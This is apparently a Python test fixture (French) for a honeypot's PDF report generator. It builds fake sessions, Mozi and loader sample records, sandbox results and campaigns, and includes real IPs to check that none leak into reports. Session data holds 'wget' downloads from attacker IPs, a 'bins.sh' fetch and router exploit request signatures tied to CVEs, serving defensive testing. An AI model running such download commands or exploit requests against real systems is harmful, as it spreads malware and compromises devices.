# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Jeu de données des rapports PDF (#4574) : sessions, charges, banc, campagnes, avec de VRAIES adresses IP pour
vérifier qu'aucune n'arrive dans le PDF. Formes relevées sur gk2 le 2026-12-08."""
import json
from datetime import date, datetime, timedelta, timezone
from pathlib import Path

FIN = date(2026, 12, 8)
SHA_MOZI = "12013662c71da69de977c04cd7021f13a70cf7bed4ca6c82acbc100464d4b0ef"
SHA_LOADER = "6d6d0ae6eebc42e157f5f3442804e60012a9ebeabb1219abb4da8c7c0d1dc023"
CAMP = "cc8545b24efad169"
CAMP_VIEILLE = "6ef4c1b311e96741"
IPS = ("196.189.198.153", "222.137.96.10", "179.43.133.154", "82.67.100.75")

ANALYSE_MOZI = {"verdict": "ver auto-propagateur de routeurs, très agressif", "score": 88,
                "techniques": ["T1190", "T1210", "T1046", "T1105", "T1564.001", "T1489"],
                "categories": {"routeur": 567, "passerelle FAI": 541, "IoT": 49}, "cves": ["CVE-2017-17215",
                "CVE-2014-8361", "CVE-2018-10561", "CVE-2018-10562"], "kev": 3, "passage": "20261208111551-fec42117",
                "premier": "2026-12-08T11:15:51Z", "dernier": "2026-12-08T11:17:21Z"}
ATTAQUES_MOZI = [
    {"proto": "tcp", "port": 37215, "signature": "POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", "flux": 188},
    {"proto": "tcp", "port": 52869, "signature": "POST /picsdesc.xml HTTP/1.1", "flux": 169},
    {"proto": "tcp", "port": 8080, "signature": "POST /GponForm/diag_Form?images/ HTTP/1.1", "flux": 186},
    {"proto": "tcp", "port": 8080, "signature": "GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm HTTP/1.1",
     "flux": 210},
    {"proto": "tcp", "port": 7574, "signature": "POST /UD/act?1 HTTP/1.1", "flux": 355},
    {"proto": "tcp", "port": 49152, "signature": "POST /soap.cgi?service=WANIPConn1 HTTP/1.1", "flux": 300},
    {"proto": "tcp", "port": 81, "signature": "GET /cgi-bin/inconnu.cgi?x=1 HTTP/1.1", "flux": 49}]


def _j(p: Path, d) -> None:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(json.dumps(d), encoding="utf-8")


def _t(jour: date, h: int, m: int = 0) -> str:
    return datetime(jour.year, jour.month, jour.day, h, m, tzinfo=timezone.utc).isoformat().replace("+00:00", "Z")


def poser(racine: Path, module, monkeypatch) -> dict:
    """Écrit le jeu sous `racine` et y pointe les chemins du module rapports_pdf."""
    ech, ana, etat, hote, sites = (racine / n for n in ("ech", "ana", "etat", "hote", "sites"))
    for n, p in (("ECHANTILLONS", ech), ("ANALYSE", ana), ("ETAT", etat), ("HOTE", hote), ("SITES", sites)):
        monkeypatch.setattr(module, n, p)
    monkeypatch.setattr(module, "NOM_SITE_LOCAL", "gk2")
    ses = []
    veille = FIN - timedelta(days=1)
    for i in range(120):   # campagne du jour, vague à 10 h
        ses.append({"id": f"20261208T10{i % 60:02d}00Z-{i:012x}", "debut": _t(FIN, 10, i % 60),
                    "src": IPS[1], "accepte": True, "commandes": ["enable", f"wget http://{IPS[1]}:5771/i"],
                    "campagne": CAMP, "protocole": "telnet", "essais": [{"utilisateur": "root"}]})
    for i in range(40):    # robots SSH sans commande, toute la journée
        h = 10 + i % 10  # 10:30 à 19:30 UTC : le même jour de UTC-9 à UTC+4 (tests indépendants du fuseau)
        ses.append({"id": f"20261208T{h:02d}3000Z-{1000 + i:012x}", "debut": _t(FIN, h, 30),
                    "src": IPS[2], "accepte": i % 2 == 0, "commandes": [], "protocole": "ssh",
                    "essais": [{"utilisateur": "0"}] * 3})
    for i in range(90):    # la veille
        ses.append({"id": f"20261207T08{i % 60:02d}00Z-{2000 + i:012x}", "debut": _t(veille, 8, i % 60),
                    "src": IPS[0], "accepte": True, "commandes": ["sh"], "campagne": CAMP_VIEILLE,
                    "protocole": "telnet", "essais": []})
    for i in range(200):   # semaine précédente
        j = FIN - timedelta(days=8 + i % 6)
        ses.append({"id": f"{j:%Y%m%d}T0900{i % 60:02d}Z-{3000 + i:012x}", "debut": _t(j, 9, i % 60),
                    "src": IPS[3], "accepte": True, "commandes": [], "protocole": "telnet", "essais": []})
    ses.append({"id": "20261208T120000Z-ffffffffffff", "debut": _t(FIN, 12), "src": "1.2.3.4", "test": True,
                "accepte": True, "commandes": ["x"]})
    _j(hote / "analyse.json", {"sessions": ses, "campagnes": []})
    _j(sites / "gk1" / "sessions.json", {"site": "gk1", "sessions": [
        {"id": "20261208T110000Z-0000000000aa", "debut": _t(FIN, 11), "src": IPS[3], "accepte": True,
         "commandes": ["uname -a"], "campagne": CAMP, "protocole": "telnet"}]})
    _j(ech / "index.json", {"echantillons": {
        SHA_MOZI: {"sha256": SHA_MOZI, "type": "elf-arm", "taille": 307960, "premiere": _t(veille, 21),
                   "derniere": _t(FIN, 3)},
        SHA_LOADER: {"sha256": SHA_LOADER, "type": "script", "taille": 1197, "premiere": _t(FIN, 6),
                     "derniere": _t(FIN, 6)}}})
    hist = [{"t": _t(FIN, 10, 5), "session": "s", "url": f"http://{IPS[1]}:5771/i", "ip": IPS[1], "sha256": SHA_MOZI},
            {"t": _t(FIN, 6), "session": "s", "url": f"http://{IPS[0]}/bins.sh", "sha256": SHA_LOADER},
            {"t": _t(FIN, 7), "session": "s", "url": f"http://{IPS[2]}/x", "resultat": "echec"}]
    (ech / "historique.jsonl").parent.mkdir(parents=True, exist_ok=True)
    (ech / "historique.jsonl").write_text("".join(json.dumps(h) + "\n" for h in hist), encoding="utf-8")
    banc = {"etat": "rapport", "passage": "banc-20261208111551-fec42117", "t": "2026-12-08T11:17:30Z", "issue": "fin",
            "appels": 151, "flux": 1457, "charges": 0, "contacts": 2587, "c2": 0, "catalogue": 0, "sortie_octets": 0,
            "zip_sha256": "c0416092cf9e23b4e33f2e90a4ff92acc21ff069b9d9828cfde24b478572d01f",
            "attaques": ATTAQUES_MOZI, "analyse": ANALYSE_MOZI}
    _j(ana / f"{SHA_MOZI}.json", {"sha256": SHA_MOZI, "famille": {"nom": "Mozi", "statut": "confirmee"},
                                  "local": {"elf": {"elf": True, "arch": "arm", "bits": 32}}, "banc": banc})
    _j(ana / f"{SHA_LOADER}.json", {"sha256": SHA_LOADER, "local": {}})
    # Rapports du banc (lus par banc_auto.resume) : la charge Mozi, et une session rejouée sans attaque.
    rap = etat / "banc" / "rapports"
    _j(rap / f"{SHA_MOZI}.json", {"session": banc["passage"], "t": banc["t"],
                                  "origine": {"empreinte": banc["zip_sha256"]},
                                  "donnees": {"issue": "fin", "appels": 151, "flux": [{}] * 3, "charges": []}})
    _j(rap / f"{SHA_MOZI}.resume.json", {"contacts": 2587, "c2": 0, "catalogue": 0, "sortie_octets": 0,
                                         "attaques": ATTAQUES_MOZI, "analyse_resume": ANALYSE_MOZI})
    _j(rap / "s-20261208T100000Z-000000000000.json", {"session": "banc-20261208120000-aaaaaaaa",
                                                       "t": "2026-12-08T12:00:00Z",
                                                       "donnees": {"issue": "fin", "appels": 3}})
    _j(rap / "s-20261208T100000Z-000000000000.resume.json", {"contacts": 0, "c2": 0})
    camp = {"id": CAMP, "sessions": 121, "sources": 2, "premiere": _t(FIN, 7, 52), "derniere": _t(FIN, 11, 27),
            "famille": "Mozi", "famille_statut": "confirmee", "sha256": [SHA_MOZI], "etat": "confirmee",
            "banc": {"passages": 2, "issues": {"fin": 2}, "contacts": 2587, "attaques": ATTAQUES_MOZI,
                     "analyse": dict(ANALYSE_MOZI, passages_analyses=1)}}
    vieille = {"id": CAMP_VIEILLE, "sessions": 90, "sources": 1, "premiere": _t(veille, 8),
               "derniere": _t(veille, 8, 59), "famille": None, "sha256": [], "etat": "observee"}
    sans = {"id": "0123456789abcdef", "sessions": 3, "sources": 1, "premiere": _t(FIN - timedelta(days=3), 1),
            "derniere": _t(FIN - timedelta(days=3), 2), "famille": None, "sha256": [], "etat": "observee"}
    _j(ana / "campagnes.json", {"campagnes": [camp, vieille, sans]})
    return {"camp": CAMP, "sha": SHA_MOZI, "sans": "0123456789abcdef", "loader": SHA_LOADER}
